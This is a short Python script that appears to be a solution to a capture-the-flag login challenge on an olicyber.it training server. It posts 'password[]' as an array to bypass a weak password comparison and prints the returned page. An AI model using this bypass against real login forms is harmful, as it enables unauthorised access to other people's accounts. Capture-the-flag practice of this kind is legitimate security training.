import requests

url = "http://clogin.challs.olicyber.it/"
r = requests.post(url, data={"password[]": ""})

print(r.text)